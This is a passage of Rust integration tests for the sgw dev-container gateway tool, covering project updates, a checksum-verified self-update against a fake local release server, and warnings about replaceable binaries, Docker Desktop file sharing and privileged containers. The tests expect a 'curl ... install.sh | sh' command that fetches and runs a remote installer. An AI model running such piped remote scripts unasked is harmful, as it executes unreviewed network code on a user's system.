        .env("FAKE_WD", dir.join(".devcontainer"))
        .output()
        .unwrap();
    assert!(
        out.status.success(),
        "{}",
        String::from_utf8_lossy(&out.stderr)
    );
    // a second init refuses
    let out = sgw(&f, &["init", dir.to_str().unwrap()]).output().unwrap();
    assert!(!out.status.success());
    assert!(String::from_utf8_lossy(&out.stderr).contains("exist already"));
    // a target this version has not got is refused before anything is written
    let other = f._tmp.path().join("sbx");
    let out = sgw(&f, &["init", "--target", "sbx", other.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(!out.status.success());
    assert!(String::from_utf8_lossy(&out.stderr).contains("not implemented"));
    assert!(!other.join(".devcontainer").exists());
}

fn sha(text: &str) -> String {
    use sha2::Digest;
    hex::encode(sha2::Sha256::digest(text.as_bytes()))
}

/// sgw.toml as an sgw from before #740 wrote it, at `version`: one top-level version, no
/// `[sekimore]`, the same `[files]`.
fn legacy_toml(dir: &Path, version: &str) {
    let toml = dir.join("sgw.toml");
    let text = std::fs::read_to_string(&toml).unwrap();
    let files = &text[text.find("[files]").expect("a [files] table")..];
    std::fs::write(
        &toml,
        format!("# Written by sgw init and sgw update. Do not edit.\nversion = \"{version}\"\n\n{files}"),
    )
    .unwrap();
}

/// sgw.toml with one file's recorded sha replaced: what an older sgw would have written.
fn record(dir: &Path, path: &str, sha: &str) {
    let toml = dir.join("sgw.toml");
    let text = std::fs::read_to_string(&toml).unwrap();
    let out: Vec<String> = text
        .lines()
        .map(|l| {
            if l.starts_with(&format!("\"{path}\" = ")) {
                format!("\"{path}\" = \"{sha}\"")
            } else {
                l.to_string()
            }
        })
        .collect();
    std::fs::write(&toml, out.join("\n") + "\n").unwrap();
}

/// #750: an existing project's compose that publishes the Web UI as `"8080:8080"`. As an older
/// sgw wrote it, `update --apply` moves it to loopback; edited (a moved host port), `--apply`
/// stops and says the change goes in compose.local.yml (#741; `verify` warns on what the
/// running gateway publishes: verify_warns_when_the_web_ui_is_published_beyond_loopback).
#[test]
fn update_moves_an_unedited_compose_to_the_loopback_publish() {
    let f = fixture();
    let dir = f._tmp.path().join("wide");
    let out = sgw(&f, &["init", dir.to_str().unwrap()]).output().unwrap();
    assert!(out.status.success());
    let compose = dir.join(".devcontainer/docker-compose.yml");
    let template = std::fs::read_to_string(&compose).unwrap();
    let loopback = "- \"127.0.0.1:8080:8080\"";
    assert!(template.contains(loopback), "{template}");
    let apply = || {
        let out = sgw(&f, &["update", "--apply", "--offline", "--yes"])
            .current_dir(&dir)
            .env("FAKE_WD", dir.join(".devcontainer"))
            .output()
            .unwrap();
        assert!(
            out.status.success(),
            "{}",
            String::from_utf8_lossy(&out.stderr)
        );
        String::from_utf8_lossy(&out.stdout).into_owned()
    };
    // as an older sgw wrote it: recorded == on disk
    let older = template.replace(loopback, "- \"8080:8080\"");
    std::fs::write(&compose, &older).unwrap();
    record(&dir, ".devcontainer/docker-compose.yml", &sha(&older));
    let stdout = apply();
    assert_eq!(
        std::fs::read_to_string(&compose).unwrap(),
        template,
        "{stdout}"
    );
    // edited: the host port moved; the apply stops, and the project's file stays
    let moved = template.replace(loopback, "- \"8091:8080\"");
    std::fs::write(&compose, &moved).unwrap();
    record(&dir, ".devcontainer/docker-compose.yml", &sha(&older));
    let out = sgw(&f, &["update", "--apply", "--offline", "--yes"])
        .current_dir(&dir)
        .env("FAKE_WD", dir.join(".devcontainer"))
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(1), "{stdout}{stderr}");
    assert!(
        stderr.contains(
            ".devcontainer/docker-compose.yml: move your change to .devcontainer/compose.local.yml"
        ),
        "{stderr}"
    );
    assert_eq!(std::fs::read_to_string(&compose).unwrap(), moved);
    assert!(!compose.with_extension("yml.sgw-new").exists());
}

/// `update` on a project the same sgw wrote: everything current. With older pins: the tags
/// move to this version. A template file as sgw wrote it that this version changes is
/// overwritten; one the project edited is left; one where both happened gets `.sgw-new`.
#[test]
fn update_reports_and_applies_against_the_embedded_template() {
    let f = fixture();
    let dir = f._tmp.path().join("upd");
    let out = sgw(&f, &["init", dir.to_str().unwrap()]).output().unwrap();
    assert!(out.status.success());
    let out = sgw(&f, &["update", "--offline"])
        .current_dir(&dir)
        .env("FAKE_WD", dir.join(".devcontainer"))
        .output()
        .unwrap();
    assert!(
        out.status.success(),
        "{}",
        String::from_utf8_lossy(&out.stderr)
    );
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(stdout.contains("Everything is up to date."), "{stdout}");

    // an older project: pins behind, and three template files in three states; sgw.toml in the
    // shape from before #740 (a pinned one asks for --to when the files are a line below it)
    let version = env!("CARGO_PKG_VERSION");
    legacy_toml(&dir, version);
    let compose = dir.join(".devcontainer/docker-compose.yml");
    let text = std::fs::read_to_string(&compose).unwrap();
    std::fs::write(
        &compose,
        text.replace(&format!("sekimore-gw:{version}"), "sekimore-gw:0.2.40"),
    )
    .unwrap();
    let dockerfile = dir.join(".devcontainer/Dockerfile");
    let text = std::fs::read_to_string(&dockerfile).unwrap();
    std::fs::write(
        &dockerfile,
        text.replace(
            &format!("sgw-devcontainer-base:{version}"),
            "sgw-devcontainer-base:0.2.38",
        ),
    )
    .unwrap();
    // "changes": post-create.sh is as an older sgw wrote it (recorded == current), and this
    // version's differs — it is overwritten
    let post_create = dir.join(".devcontainer/scripts/post-create.sh");
    let older = "#!/bin/sh\n# post-create of an older version\n";
    std::fs::write(&post_create, older).unwrap();
    record(&dir, ".devcontainer/scripts/post-create.sh", &sha(older));
    // #741: the project's own files: edited, and never a line of the table nor written
    let gitignore = dir.join(".devcontainer/.gitignore");
    let mine = std::fs::read_to_string(&gitignore).unwrap() + "# mine\n";
    std::fs::write(&gitignore, &mine).unwrap();
    let splash = dir.join(".devcontainer/zsh-config/rc.d/99-splash.zsh");
    std::fs::write(&splash, "echo mine\n").unwrap();
    // devcontainer.json as a version before #741 wrote it: without compose.local.yml, which is
    // not there either; both are written, the project's compose first
    let dcj = dir.join(".devcontainer/devcontainer.json");
    let before_741 = std::fs::read_to_string(&dcj)
        .unwrap()
        .replace(", \"compose.local.yml\"]", "]");
    std::fs::write(&dcj, &before_741).unwrap();
    record(&dir, ".devcontainer/devcontainer.json", &sha(&before_741));
    let compose_local = dir.join(".devcontainer/compose.local.yml");
    std::fs::remove_file(&compose_local).unwrap();

    let out = sgw(&f, &["update", "--offline"])
        .current_dir(&dir)
        .output()
        .unwrap();
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(
        // #480: the columns are as wide as what they hold
        stdout.contains(&format!("gateway 0.2.40 {version}")),
        "{stdout}"
    );
    let line = |path: &str| {
        stdout
            .lines()
            .find(|l| l.trim_start().starts_with(path))
            .unwrap_or_else(|| panic!("no line for {path} in {stdout}"))
            .to_string()
    };
    assert!(
        line(".devcontainer/scripts/post-create.sh").contains("changes"),
        "{stdout}"
    );
    assert!(
        line(".devcontainer/devcontainer.json").contains("changes"),
        "{stdout}"
    );
    assert!(
        line(".devcontainer/compose.local.yml")
            .contains("new — the project's own compose settings"),
        "{stdout}"
    );
    for own in [
        ".devcontainer/.gitignore",
        ".devcontainer/zsh-config/rc.d/99-splash.zsh",
        // config.yml is the project's own and has no line of its own; its template is the sample
        ".devcontainer/config/config.yml ",
    ] {
        assert!(
            !stdout.contains(own),
            "update says nothing about a file it never writes: {stdout}"
        );
    }
    assert!(
        line(".devcontainer/docker-compose.yml").contains("rewritten"),
        "the tag line: {stdout}"
    );
    assert!(stdout.contains("To apply: sgw update --apply"), "{stdout}");
    // --notes: the UPGRADING sections crossed (0.2.44 and 0.2.45 are between 0.2.40 and now)
    let out = sgw(&f, &["update", "--notes", "--offline"])
        .current_dir(&dir)
        .output()
        .unwrap();
    let notes = String::from_utf8_lossy(&out.stdout);
    assert!(notes.contains("## 0.2.44"), "{notes}");
    // --apply (the gateway is "running" in the fake docker, --yes recreates it)
    let out = sgw(&f, &["update", "--apply", "--offline", "--yes"])
        .current_dir(&dir)
        .env("FAKE_WD", dir.join(".devcontainer"))
        .output()
        .unwrap();
    assert!(
        out.status.success(),
        "{}",
        String::from_utf8_lossy(&out.stderr)
    );
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(
        stdout.contains(&format!("gateway: 0.2.40 → {version}")),
        "{stdout}"
    );
    assert!(
        stdout.contains("wrote .devcontainer/scripts/post-create.sh"),
        "{stdout}"
    );
    let at_local = stdout
        .find("wrote .devcontainer/compose.local.yml")
        .unwrap_or_else(|| panic!("{stdout}"));
    let at_dcj = stdout
        .find("wrote .devcontainer/devcontainer.json")
        .unwrap_or_else(|| panic!("{stdout}"));
    assert!(at_local < at_dcj, "the listed file first: {stdout}");
    assert!(stdout.contains("wrote sgw.toml"), "{stdout}");
    assert!(std::fs::read_to_string(&compose)
        .unwrap()
        .contains(&format!("sekimore-gw:{version}")));
    assert!(std::fs::read_to_string(&dockerfile)
        .unwrap()
        .contains(&format!("sgw-devcontainer-base:{version}")));
    assert_ne!(
        std::fs::read_to_string(&post_create).unwrap(),
        older,
        "overwritten"
    );
    assert!(std::fs::read_to_string(&dcj)
        .unwrap()
        .contains("\"compose.local.yml\"]"));
    assert!(compose_local.is_file());
    assert_eq!(
        std::fs::read_to_string(&gitignore).unwrap(),
        mine,
        "left alone"
    );
    assert_eq!(
        std::fs::read_to_string(&splash).unwrap(),
        "echo mine\n",
        "left alone"
    );
    assert!(!stdout.contains("sgw-new"), "{stdout}");
    assert!(
        log(&f).contains(" up -d --force-recreate --remove-orphans sekimore-gw"),
        "the gateway was recreated"
    );
    assert!(stdout.contains("Rebuild Container"), "{stdout}");
    // and now: nothing to apply
    let out = sgw(&f, &["update", "--offline"])
        .current_dir(&dir)
        .output()
        .unwrap();
    assert!(String::from_utf8_lossy(&out.stdout).contains("Everything is up to date."));
    // the project's compose.local.yml, once there, is never written again
    std::fs::write(&compose_local, "services: {}\n").unwrap();
    let out = sgw(&f, &["update", "--apply", "--offline", "--yes"])
        .current_dir(&dir)
        .output()
        .unwrap();
    assert!(out.status.success());
    assert_eq!(
        std::fs::read_to_string(&compose_local).unwrap(),
        "services: {}\n"
    );
}

/// A project from the mise era: `.devcontainer/sgw/` and a mise.toml that includes it. `update
/// --apply` removes the directory, takes the includes out and keeps the project's own task,
/// writes sgw.toml — and refuses when the directory holds something sgw did not put there.
#[test]
fn update_moves_a_project_off_the_mise_layer() {
    let f = fixture();
    let dir = f._tmp.path().join("old");
    sgw(&f, &["init", dir.to_str().unwrap()]).output().unwrap();
    std::fs::remove_file(dir.join("sgw.toml")).unwrap();
    let old = dir.join(".devcontainer/sgw");
    std::fs::create_dir_all(&old).unwrap();
    for name in [
        "sgw.sh",
        "vscode.sh",
        "upgrade.sh",
        "post-start.sh",
        "tasks.mise.toml",
        "gateway.mise.toml",
        "MANIFEST",
    ] {
        std::fs::write(old.join(name), "old\n").unwrap();
    }
    let mise = dir.join("mise.toml");
    std::fs::write(
        &mise,
        "# The day-to-day operations\n[task_config]\nincludes = [\".devcontainer/sgw/tasks.mise.toml\", \".devcontainer/sgw/gateway.mise.toml\"]\n\n[env]\nSGW = \"{{config_root}}/.devcontainer/sgw/sgw.sh\"\n\n[tasks.mine]\nrun = \"echo mine\"\n",
    )
    .unwrap();
    // the start line of the mise era, which names a file the migration removes
    let dcj = dir.join(".devcontainer/devcontainer.json");
    let text = std::fs::read_to_string(&dcj).unwrap();
    std::fs::write(
        &dcj,
        text.replace(
            "\"postStartCommand\": \"sgw-post-start\"",
            "\"postStartCommand\": \"sh /workspace/.devcontainer/sgw/post-start.sh\"",
        ),
    )
    .unwrap();
    // a file of the project's own in the directory stops the removal
    std::fs::write(old.join("notes.txt"), "keep\n").unwrap();
    let out = sgw(&f, &["update", "--offline"])
        .current_dir(&dir)
        .output()
        .unwrap();
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(
        stdout.contains(".devcontainer/sgw/ (the mise layer)"),
        "{stdout}"
    );
    assert!(stdout.contains("notes.txt"), "{stdout}");
    // (forced past the edited devcontainer.json, which stops it first: below)
    let out = sgw(&f, &["update", "--apply", "--offline", "--yes", "--force"])
        .current_dir(&dir)
        .output()
        .unwrap();
    assert_eq!(out.status.code(), Some(1));
    assert!(String::from_utf8_lossy(&out.stderr).contains("notes.txt"));
    assert!(old.is_dir() && mise.is_file());
    std::fs::remove_file(old.join("notes.txt")).unwrap();
    // #741: devcontainer.json is sgw's, and its start line was edited: the apply stops there
    let out = sgw(&f, &["update", "--apply", "--offline", "--yes"])
        .current_dir(&dir)
        .output()
        .unwrap();
    assert_eq!(out.status.code(), Some(1));
    assert!(
        String::from_utf8_lossy(&out.stderr).contains("devcontainer.local.json"),
        "{}",
        String::from_utf8_lossy(&out.stderr)
    );
    assert!(old.is_dir() && mise.is_file());
    // now it goes, with this version's devcontainer.json
    let out = sgw(&f, &["update", "--apply", "--offline", "--yes", "--force"])
        .current_dir(&dir)
        .output()
        .unwrap();
    assert!(
        out.status.success(),
        "{}",
        String::from_utf8_lossy(&out.stderr)
    );
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(stdout.contains("removed .devcontainer/sgw/"), "{stdout}");
    assert!(!old.exists());
    let text = std::fs::read_to_string(&dcj).unwrap();
    assert!(
        text.contains("\"postStartCommand\": \"sgw-post-start\""),
        "the start line follows the removed script: {text}"
    );
    assert!(
        !stdout.contains("make devcontainer.json's postStartCommand"),
        "{stdout}"
    );
    let text = std::fs::read_to_string(&mise).unwrap();
    assert!(!text.contains(".devcontainer/sgw/"), "{text}");
    assert!(
        text.contains("[tasks.mine]\nrun = \"echo mine\"\n"),
        "{text}"
    );
    assert!(
        !stdout.contains("git rm mise.toml"),
        "a task of its own stays: {stdout}"
    );
    assert!(dir.join("sgw.toml").is_file());
    // a second update: nothing left to do
    let out = sgw(&f, &["update", "--offline"])
        .current_dir(&dir)
        .output()
        .unwrap();
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(stdout.contains("Everything is up to date."), "{stdout}");
    // a mise.toml with nothing of its own is named for removal
    let dir2 = f._tmp.path().join("old2");
    sgw(&f, &["init", dir2.to_str().unwrap()]).output().unwrap();
    std::fs::write(
        dir2.join("mise.toml"),
        "[task_config]\nincludes = [\".devcontainer/sgw/tasks.mise.toml\"]\n",
    )
    .unwrap();
    let out = sgw(&f, &["update", "--apply", "--offline", "--yes"])
        .current_dir(&dir2)
        .output()
        .unwrap();
    assert!(String::from_utf8_lossy(&out.stdout).contains("git rm mise.toml"));
}

// ---- #294: sgw self-update ----

/// A one-member tar.gz the way the release workflow writes it (`tar czf … sgw`).
fn release_archive(body: &[u8]) -> Vec<u8> {
    use std::io::Write;
    let mut header = vec![0u8; 512];
    header[..3].copy_from_slice(b"sgw");
    header[100..107].copy_from_slice(b"0000755");
    header[124..135].copy_from_slice(format!("{:011o}", body.len()).as_bytes());
    header[156] = b'0';
    header[148..156].copy_from_slice(b"        ");
    let sum: u32 = header.iter().map(|b| *b as u32).sum();
    header[148..155].copy_from_slice(format!("{sum:06o}\0").as_bytes());
    let mut tar = header;
    tar.extend_from_slice(body);
    tar.resize(512 + body.len().div_ceil(512) * 512, 0);
    tar.extend_from_slice(&[0u8; 1024]);
    let mut gz = flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::fast());
    gz.write_all(&tar).unwrap();
    gz.finish().unwrap()
}

/// A release server of one version: answers the archive and its .sha256, records the paths.
fn release_server(
    archive: Vec<u8>,
    sha_line: String,
) -> (String, std::sync::Arc<std::sync::Mutex<Vec<String>>>) {
    use std::io::{Read, Write};
    let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let addr = listener.local_addr().unwrap();
    let seen = std::sync::Arc::new(std::sync::Mutex::new(Vec::new()));
    let seen2 = seen.clone();
    std::thread::spawn(move || {
        for stream in listener.incoming().flatten() {
            let mut s = stream;
            let mut buf = vec![0u8; 4096];
            let n = s.read(&mut buf).unwrap_or(0);
            let req = String::from_utf8_lossy(&buf[..n]).into_owned();
            let path = req
                .lines()
                .next()
                .unwrap_or("")
                .split_whitespace()
                .nth(1)
                .unwrap_or("")
                .to_string();
            seen2.lock().unwrap().push(path.clone());
            let (status, body): (&str, Vec<u8>) = if path.ends_with(".tar.gz.sha256") {
                ("200 OK", sha_line.as_bytes().to_vec())
            } else if path.ends_with(".tar.gz") {
                ("200 OK", archive.clone())
            } else {
                ("404 Not Found", Vec::new())
            };
            let head = format!(
                "HTTP/1.1 {status}\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                body.len()
            );
            let _ = s.write_all(head.as_bytes());
            let _ = s.write_all(&body);
        }
    });
    (format!("http://{addr}/releases"), seen)
}

/// The whole thing against a server of the test's own: the copy of sgw that ran the command is
/// the file that gets replaced, the digest is checked, and the paths are install.sh's.
#[test]
fn self_update_replaces_the_running_binary_from_the_release() {
    use sha2::Digest;
    let f = fixture();
    let sgw_binary = std::fs::read(env!("CARGO_BIN_EXE_sgw")).unwrap();
    let copy = f.bin.join("sgw-copy");
    write_executable(&copy, &sgw_binary);
    let fake = b"#!/bin/sh\necho 'sgw 9.9.9 (fake)'\n".to_vec();
    let archive = release_archive(&fake);
    let sum = hex::encode(sha2::Sha256::digest(&archive));
    let (base, seen) = release_server(archive.clone(), format!("{sum}  sgw-x.tar.gz\n"));
    let out = Command::new(&copy)
        .args(["self-update", "--version", "9.9.9"])
        .env("SGW_RELEASES_URL", &base)
        .env("SEKIMORE_LANG", "en")
        .env_remove("DEVCONTAINER")
        .current_dir(&f.project)
        .output()
        .unwrap();
    let stdout = String::from_utf8_lossy(&out.stdout);
    let stderr = String::from_utf8_lossy(&out.stderr);
    assert!(out.status.success(), "{stdout}\n{stderr}");
    assert_eq!(
        std::fs::read(&copy).unwrap(),
        fake,
        "the running binary was replaced"
    );
    assert!(stdout.contains("→ sgw 9.9.9 (fake)"), "{stdout}");
    let paths = seen.lock().unwrap().clone();
    assert!(
        paths
            .iter()
            .any(|p| p.ends_with("/releases/download/v9.9.9/sgw-")
                || p.contains("/releases/download/v9.9.9/sgw-")),
        "the asset path is install.sh's: {paths:?}"
    );
    assert!(
        paths.iter().any(|p| p.ends_with(".tar.gz.sha256")),
        "{paths:?}"
    );

    // a wrong digest leaves the binary alone
    let copy2 = f.bin.join("sgw-copy2");
    write_executable(&copy2, &sgw_binary);
    let before = std::fs::read(&copy2).unwrap();
    let (base, _) = release_server(archive, format!("{}  sgw-x.tar.gz\n", "0".repeat(64)));
    let out = Command::new(&copy2)
        .args(["self-update", "--version", "9.9.9"])
        .env("SGW_RELEASES_URL", &base)
        .env("SEKIMORE_LANG", "en")
        .env_remove("DEVCONTAINER")
        .current_dir(&f.project)
        .output()
        .unwrap();
    assert!(!out.status.success());
    assert!(String::from_utf8_lossy(&out.stderr).contains("sha256 mismatch"));
    assert_eq!(std::fs::read(&copy2).unwrap(), before);
}

/// #800: an sgw in a directory this user cannot write (root's, as install.sh puts it) is not
/// replaced by sgw: it names the install script for that directory and stops before fetching
/// anything, and writes nothing elsewhere.
#[test]
fn self_update_in_root_s_directory_names_the_install_script() {
    use std::os::unix::fs::PermissionsExt;
    // SAFETY: no preconditions
    if unsafe { libc::geteuid() } == 0 {
        return;
    }
    let f = fixture();
    let sgw_binary = std::fs::read(env!("CARGO_BIN_EXE_sgw")).unwrap();
    let dir = f._tmp.path().join("root-s");
    std::fs::create_dir_all(&dir).unwrap();
    let copy = dir.join("sgw");
    write_executable(&copy, &sgw_binary);
    std::fs::set_permissions(&dir, std::fs::Permissions::from_mode(0o555)).unwrap();
    let (base, seen) = release_server(Vec::new(), String::new());
    let out = Command::new(&copy)
        .args(["self-update", "--version", "9.9.9"])
        .env("SGW_RELEASES_URL", &base)
        .env("SEKIMORE_LANG", "en")
        .env_remove("DEVCONTAINER")
        .current_dir(&f.project)
        .output()
        .unwrap();
    std::fs::set_permissions(&dir, std::fs::Permissions::from_mode(0o755)).unwrap();
    let stderr = String::from_utf8_lossy(&out.stderr);
    assert_eq!(out.status.code(), Some(1), "{stderr}");
    let dir = dir.canonicalize().unwrap();
    assert!(stderr.contains("which you can't write"), "{stderr}");
    assert!(
        // the script of this sgw's release (one before 0.3.2-beta.9 would install into the
        // home), installing the version asked for
        stderr.contains(&format!(
            "releases/download/v{}/install.sh | sh -s -- --version 9.9.9 --to {}",
            env!("CARGO_PKG_VERSION"),
            dir.display()
        )),
        "{stderr}"
    );
    assert_eq!(std::fs::read(&copy).unwrap(), sgw_binary, "left as it was");
    assert!(seen.lock().unwrap().is_empty(), "nothing fetched");
    let left: Vec<_> = std::fs::read_dir(&dir).unwrap().collect();
    assert_eq!(left.len(), 1, "nothing written beside it");
}

/// #800: `sgw check` says, on stderr, when sgw is where the dev container (the home) or this
/// user could replace it, judged by what a link resolves to; nothing when it is root's. The
/// exit is the relay's either way.
#[test]
fn check_warns_when_sgw_is_where_it_can_be_replaced() {
    let f = fixture();
    let quiet = sgw(&f, &["check"]).output().unwrap();
    assert!(quiet.status.success());
    let stderr = String::from_utf8_lossy(&quiet.stderr);
    assert!(
        !stderr.contains("#800"),
        "root's sgw: nothing said: {stderr}"
    );

    let home = f._tmp.path().join("home");
    let exe = home.join(".local/bin/sgw");
    std::fs::create_dir_all(exe.parent().unwrap()).unwrap();
    write_executable(&exe, b"#!/bin/sh\n");
    let exe = exe.canonicalize().unwrap();
    let link = f._tmp.path().join("elsewhere/sgw");
    std::fs::create_dir_all(link.parent().unwrap()).unwrap();
    std::os::unix::fs::symlink(&exe, &link).unwrap();
    for judged in [&exe, &link] {
        let out = sgw(&f, &["check"])
            .env("HOME", &home)
            .env("SGW_TEST_EXE", judged)
            .output()
            .unwrap();
        assert!(out.status.success());
        let stderr = String::from_utf8_lossy(&out.stderr);
        assert!(
            stderr.contains(&format!("WARNING: this sgw ({})", exe.display())),
            "{stderr}"
        );
        assert!(stderr.contains("is in the home directory"), "{stderr}");
        // H1 of the review: the script of this sgw's release, never latest/ (the newest stable
        // one, which during a prerelease line is older), from curl reading no ~/.curlrc
        let v = env!("CARGO_PKG_VERSION");
        assert!(
            stderr.contains(&format!(
                "  curl -q -fsSL --proto '=https' https://github.com/Amakata/sekimore-gw/releases/download/v{v}/install.sh | sh -s -- --version {v}\n"
            )),
            "{stderr}"
        );
        assert!(!stderr.contains("latest/"), "{stderr}");
        // zsh (EQUALS on) must not expand `=https`: the word is quoted (Issue #803)
        let line = stderr
            .lines()
            .find(|l| l.trim_start().starts_with("curl -q"))
            .unwrap();
        let script = format!(
            "setopt equals; curl() {{ printf 'ARG:%s\\n' \"$@\"; }}; sh() {{ cat; }}; {line}"
        );
        if let Ok(z) = Command::new("zsh").args(["-c", &script]).output() {
            let zerr = String::from_utf8_lossy(&z.stderr);
            assert!(z.status.success() && !zerr.contains("not found"), "{zerr}");
            assert!(String::from_utf8_lossy(&z.stdout).contains("ARG:=https\n"));
        }
        assert!(
            stderr.contains(&format!("  rm {}\n", exe.display())),
            "{stderr}"
        );
    }

    // SAFETY: no preconditions
    if unsafe { libc::geteuid() } != 0 {
        let mine = f._tmp.path().join("opt/sgw");
        std::fs::create_dir_all(mine.parent().unwrap()).unwrap();
        write_executable(&mine, b"#!/bin/sh\n");
        let out = sgw(&f, &["check"])
            .env("SGW_TEST_EXE", &mine)
            .output()
            .unwrap();
        assert!(out.status.success());
        let stderr = String::from_utf8_lossy(&out.stderr);
        assert!(stderr.contains("WARNING: this sgw"), "{stderr}");
        assert!(stderr.contains("is yours"), "{stderr}");
    }
}

/// #814: a home with Docker Desktop's settings file in it, `text` its content (None: no file).
fn desktop_home(f: &Fixture, name: &str, file: &str, text: Option<&str>) -> PathBuf {
    let home = f._tmp.path().join(name).join("me");
    let dir = home.join("Library/Group Containers/group.com.docker");
    std::fs::create_dir_all(&dir).unwrap();
    if let Some(t) = text {
        std::fs::write(dir.join(file), t).unwrap();
    }
    home
}

/// #814: Docker Desktop's File sharing, read from a fake settings file. The home's parent
/// listed (or no list: the default) warns in `verify` and `check`, naming the entry, how to
/// narrow it and the file; a list of project folders passes, said as a hint; no file is a skip.
#[test]
fn verify_and_check_warn_when_docker_desktop_shares_the_home() {
    let title = "host: Docker Desktop's File sharing leaves your home out (#814)";
    let f = fixture();
    let run = |home: &Path, cmd: &str| {
        let out = sgw(&f, &[cmd])
            .env("HOME", home)
            .env("SGW_TEST_DESKTOP_MAC", "1")
            .output()
            .unwrap();
        text(&out)
    };
    let section = |stdout: &str| -> String {
        // a passing or skipped item is one line
        if let Some(l) = stdout
            .lines()
            .find(|l| l.contains(title) && !l.starts_with("=="))
        {
            return l.to_string();
        }
        let at = stdout
            .find(&format!("== {title}"))
            .unwrap_or_else(|| panic!("{stdout}"));
        let s = &stdout[at..];
        s[..s.find("\n\n").unwrap_or(s.len())].to_string()
    };

    // the home's parent, in the current file's spelling
    let users = f._tmp.path().join("shared");
    let listed = format!(
        r#"{{"AutoStart":false,"FilesharingDirectories":["{}","/private","/var/folders"]}}"#,
        users.display()
    );
    let home = desktop_home(&f, "shared", "settings-store.json", Some(&listed));
    let (stdout, _) = run(&home, "verify");
    let s = section(&stdout);
    assert!(
        s.contains("WARN: WARNING: Docker Desktop's File sharing covers your home"),
        "{s}"
    );
    assert!(
        s.contains(&format!("({}, read from", users.display())),
        "{s}"
    );
    assert!(
        !s.contains(", /private"),
        "only the entry that holds the home: {s}"
    );
    assert!(s.contains("Settings → Resources → File sharing"), "{s}");
    assert!(s.contains("settings-store.json"), "{s}");
    assert!(!s.contains("FAIL"), "a warning: {s}");
    let (_, stderr) = run(&home, "check");
    assert!(
        stderr.contains("WARNING: Docker Desktop's File sharing covers your home")
            && stderr.contains(&users.display().to_string()),
        "{stderr}"
    );

    // the older file, with no list: Docker Desktop's default, which holds /Users
    let home = desktop_home(
        &f,
        "default",
        "settings.json",
        Some(r#"{"autoStart":true}"#),
    );
    let (stdout, _) = run(&home, "verify");
    let s = section(&stdout);
    assert!(
        s.contains("settings.json sets no File sharing list")
            && s.contains("its default, which has /Users"),
        "{s}"
    );

    // narrowed to the project folders: OK, and said to be read from a file dev can write
    let narrowed = format!(
        r#"{{"filesharingDirectories":["{}","/private","/var/folders"]}}"#,
        f.project.display()
    );
    let home = desktop_home(&f, "narrowed", "settings.json", Some(&narrowed));
    let (stdout, _) = run(&home, "verify");
    assert!(
        stdout.lines().any(|l| l == format!("OK   {title}")),
        "{stdout}"
    );
    let (_, stderr) = run(&home, "check");
    assert!(!stderr.contains("File sharing"), "{stderr}");

    // an empty list: what Docker Desktop shares then is not known, so a warning
    let home = desktop_home(
        &f,
        "empty",
        "settings-store.json",
        Some(r#"{"FilesharingDirectories":[]}"#),
    );
    let s = section(&run(&home, "verify").0);
    assert!(s.contains("lists no File sharing folder"), "{s}");

    // the current file a broken link: unreadable, never passed over for the older file
    let home = desktop_home(&f, "link", "settings.json", Some(&narrowed));
    std::os::unix::fs::symlink(
        f._tmp.path().join("gone.json"),
        home.join("Library/Group Containers/group.com.docker/settings-store.json"),
    )
    .unwrap();
    let s = section(&run(&home, "verify").0);
    assert!(
        s.contains("cannot read Docker Desktop's File sharing list")
            && s.contains("settings-store.json (a symbolic link)"),
        "{s}"
    );

    // no settings file, Docker Desktop not installed: skipped (never OK)
    let home = desktop_home(&f, "none", "settings.json", None);
    let (stdout, _) = run(&home, "verify");
    let s = section(&stdout);
    assert!(s.contains("no Docker Desktop on this Mac"), "{s}");
    assert!(!s.contains("OK"), "{s}");
    let (_, stderr) = run(&home, "check");
    assert!(!stderr.contains("File sharing"), "{stderr}");
    // installed, but no settings file: its default, a warning
    let out = sgw(&f, &["verify"])
        .env("HOME", &home)
        .env("SGW_TEST_DESKTOP_MAC", "1")
        .env("SGW_TEST_DESKTOP_INSTALLED", "1")
        .output()
        .unwrap();
    let s = section(&text(&out).0);
    assert!(
        s.contains("Docker Desktop is installed, but there is no settings file"),
        "{s}"
    );
}

/// #873: on Docker Engine (not a Mac) a privileged dev reaches this host's disks: `sgw check`
/// and `sgw verify` warn once, pointing at #768, and do not fail for it. A dev that is not
/// privileged passes; macOS is skipped whatever dev runs; a docker that does not answer is a
/// skip that says why. Every dev container of the stack is asked, an exited one too, and one
/// privileged is enough; another project's is not this one's. Only with no dev container at
/// all does the running stack's compose say: dev can edit it.
#[test]
fn verify_and_check_warn_when_a_privileged_dev_reaches_a_linux_host_s_disks() {
    let title = "host: dev does not run privileged on Docker Engine, where it would reach this host's disks (#873)";
    let warning =
        "WARNING: dev runs privileged on Docker Engine, so it can read and write this host's disks";
    let f = fixture();
    let home = f._tmp.path().join("home");
    std::fs::create_dir_all(&home).unwrap();
    let run = |cmd: &str, env: &[(&str, &str)]| {
        let mut c = sgw(&f, &[cmd]);
        c.env("HOME", &home);
        for (k, v) in env {
            c.env(k, v);
        }
        c.output().unwrap()
    };
    let section = |stdout: &str| -> String {
        if let Some(l) = stdout
            .lines()
            .find(|l| l.contains(title) && !l.starts_with("=="))
        {
            return l.to_string();
        }
        let at = stdout
            .find(&format!("== {title}"))
            .unwrap_or_else(|| panic!("{stdout}"));
        let s = &stdout[at..];
        s[..s.find("\n\n").unwrap_or(s.len())].to_string()
    };

    // Docker Engine, dev privileged: a warning, once, naming what it reaches and #768
    let priv_ = [("FAKE_PRIVILEGED", "true")];
    let out = run("check", &priv_);
    let (stdout, stderr) = text(&out);
    assert!(out.status.success(), "a warning, not a failure: {stderr}");
    assert_eq!(stderr.matches(warning).count(), 1, "{stderr}");
    assert!(
        stderr.contains("the store's passphrase, the approvals, sgw's records, the signing key")
            && stderr.contains("the fix is tracked in #768"),
        "{stderr}"
    );
    assert!(!stdout.contains(warning), "{stdout}");
    assert!(log(&f).contains("inspect -f {{.HostConfig.Privileged}} cid123"));
    let (stdout, _) = text(&run("verify", &priv_));
